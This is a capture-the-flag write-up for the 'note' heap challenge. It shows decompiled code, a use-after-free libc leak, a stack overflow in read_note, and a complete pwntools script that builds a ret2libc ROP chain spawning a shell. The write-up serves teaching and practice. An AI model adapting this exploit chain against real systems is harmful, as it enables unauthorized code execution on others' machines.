# Note

Check libc version:
```sh
$ strings libc.so.6 | grep "GNU"
GLIBC_ABI_GNU2_TLS
GNU C Library (Debian GLIBC 2.41-12+deb13u5) stable release version 2.41.
Compiled by GNU CC version 14.2.0.
```

Check binary protections:
```sh
$ checksec --file note      
[*] '/home/kali/ctf/blahaj-quals-2026/pwn/note/note'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    RUNPATH:    b'.'
    Stripped:   No
```

Running the program:
```sh
$ ./note   
Note v1.0
1. Store Note
2. Delete Note
3. View Note
Type anything else to exit.
> 1

What would you like to store in the note?
> hi

Written!
Think you can screw with the top chunk? House of Force? Chud heap payload vs unstoppable guard chunk haha try again
Note v1.0
1. Store Note
2. Delete Note
3. View Note
Type anything else to exit.
> 3

Reading your carefuly safekept note...
How much do you want to read?
> 8

You stored:
hi

Read!
Note v1.0
1. Store Note
2. Delete Note
3. View Note
Type anything else to exit.
> 2

Erasing your note from our mind...
Note v1.0
1. Store Note
2. Delete Note
3. View Note
Type anything else to exit.
> 2

Erasing your note from our mind...
double free or corruption (!prev)
zsh: IOT instruction  ./note
```

Seems like we are only dealing with one chunk.

Also there is no edit note functionality.

Looking at the functions:

Store not:
```c
int store_note()
{
  note = (char *)malloc(0x600uLL);
  printf("\nWhat would you like to store in the note?\n> ");
  fgets(note, 0x600, stdin);
  puts("\nWritten!");
  malloc(0x20uLL);
  return puts(
           "Think you can screw with the top chunk? House of Force? Chud heap payload vs unstoppable guard chunk haha try again");
}
```

Read note:
```c
int read_note()
{
  int n; // eax
  char s[16]; // [rsp+0h] [rbp-110h] BYREF
  char dest[256]; // [rsp+10h] [rbp-100h] BYREF

  puts("\nReading your carefuly safekept note...");
  printf("How much do you want to read?\n> ");
  fgets(s, 16, stdin);
  n = atoi(s);
  memcpy(dest, note, n);
  puts("\nYou stored:");
  printf("%s", dest);
  return puts("\nRead!");
}
```

Delete note:
```c
void delete_note()
{
  puts("\nErasing your note from our mind...");
  free(note);
}
```

There is no check in delete and free, meaning we can double free / read the freed chunk.

Since we can read from a freed unsorted bin chunk, it gives us a libc leak.

Additionally, in `read_note` there is a buffer overflow vulnerability where we can read more than `256` bytes into the local variable `dest`.

So our exploit will be:
1. Get libc leak from allocate --> free --> read
2. Allocate note again containing our ROP payload
3. Call read_note to `memcpy` into `dest` and ret2libc

Viewing offset of return address from input:
```
pwndbg> stack 50
00:0000│ rsp 0x7fffffffd8f0 ◂— 0x7fffff000a38 /* '8\n' */
01:0008│-108 0x7fffffffd8f8 ◂— 0
02:0010│-100 0x7fffffffd900 ◂— 'AAAAAAAA'
...
22:0110│ rbp 0x7fffffffda00 —▸ 0x7fffffffda20 ◂— 1
23:0118│+008 0x7fffffffda08 —▸ 0x55555555543d (main+109) ◂— jmp main+121
24:0120│+010 0x7fffffffda10 ◂— 0
...
pwndbg> p/x 0x7fffffffda08 - 0x7fffffffd900
$1 = 0x108
```

Payload:
```python
rop = ROP(libc)
pop_rsi = rop.find_gadget(["pop rsi", "ret"])[0]
pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]
ret = rop.find_gadget(["ret"])[0]
binsh = next(libc.search(b"/bin/sh"))

payload = b"\x00" * 0x108
payload += p64(ret)
payload += p64(pop_rsi)
payload += p64(0)
payload += p64(pop_rdi)
payload += p64(binsh)
payload += p64(libc.sym.system)
```

Full script:
```python
from pwn import *
# Binary filename
exe = './note'

# Allows you to switch between local/GDB/remote from terminal
def start(argv=[], *a, **kw):
    if args.GDB:  # Set GDBscript below
        context.terminal = ["tmux", "splitw", "-h"]
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:  # ('server', 'port')
        return remote(sys.argv[1], sys.argv[2], *a, **kw)
    else:  # Run locally
        return process([exe] + argv, *a, **kw)

sla = lambda a, b: io.sendlineafter(a, b)
sa = lambda a, b: io.sendafter(a, b)
sl = lambda a: io.sendline(a)
s = lambda a: io.send(a)
rl = lambda: io.recvline()
ru = lambda a: io.recvuntil(a)
rn = lambda a: io.recvn(a)
uu32 = lambda data: u32(data.ljust(4, b'\x00'))
uu64 = lambda data: u64(data.ljust(8, b'\x00'))

# Specify GDB script here (breakpoints etc)
gdbscript = '''
init-pwndbg
brva 0x12D8
brva 0x13A8
continue
'''.format(**locals())

# This will automatically get context arch, bits, os etc
elf = context.binary = ELF(exe, checksec=False)
# Change logging level to help with debugging (error/warning/info/debug)
context.log_level = 'debug'

# ===========================================================
#                    EXPLOIT GOES HERE
# ===========================================================

# Lib-C library, can use pwninit/patchelf to patch binary
libc = elf.libc
# ld = ELF("./ld-2.27.so")

io = start()

# change token as needed
token = b">"

# helper functions
def malloc(data):
    sla(token, b"1")
    if len(data) < 0x600:
        sla(token, data)
    else:
        sa(token, data)
    return
 
def free():
    sla(token, b"2")
 
def puts(size):
    sla(token, b"3")
    sla(token, str(size).encode())
    ru(b"stored:\n")
    return ru(b"\nRead!")[:-6]
 
def read(idx, data):
    sla(token, b"read")
    sla(b"Index: ", str(idx).encode())
    # sla(b"Size: ", str(len(data)).encode())
    sleep(0.1)
    io.send(data)

def mangle_ptr(ptr, key):
    return ptr ^ key

# write code here
malloc(b"A"*0x20)

free()
libc_leak = uu64(puts(0x20)[:8])
libc.address = libc_leak - 0x1e5b20
info(f"Libc leak: {hex(libc_leak)}")
info(f"Libc base: {hex(libc.address)}")

rop = ROP(libc)
pop_rsi = rop.find_gadget(["pop rsi", "ret"])[0]
pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]
ret = rop.find_gadget(["ret"])[0]
binsh = next(libc.search(b"/bin/sh"))

payload = b"\x00" * 0x108
payload += p64(ret)
payload += p64(pop_rsi)
payload += p64(0)
payload += p64(pop_rdi)
payload += p64(binsh)
payload += p64(libc.sym.system)

malloc(payload)
puts(len(payload))


# Got shell?
io.interactive()
```
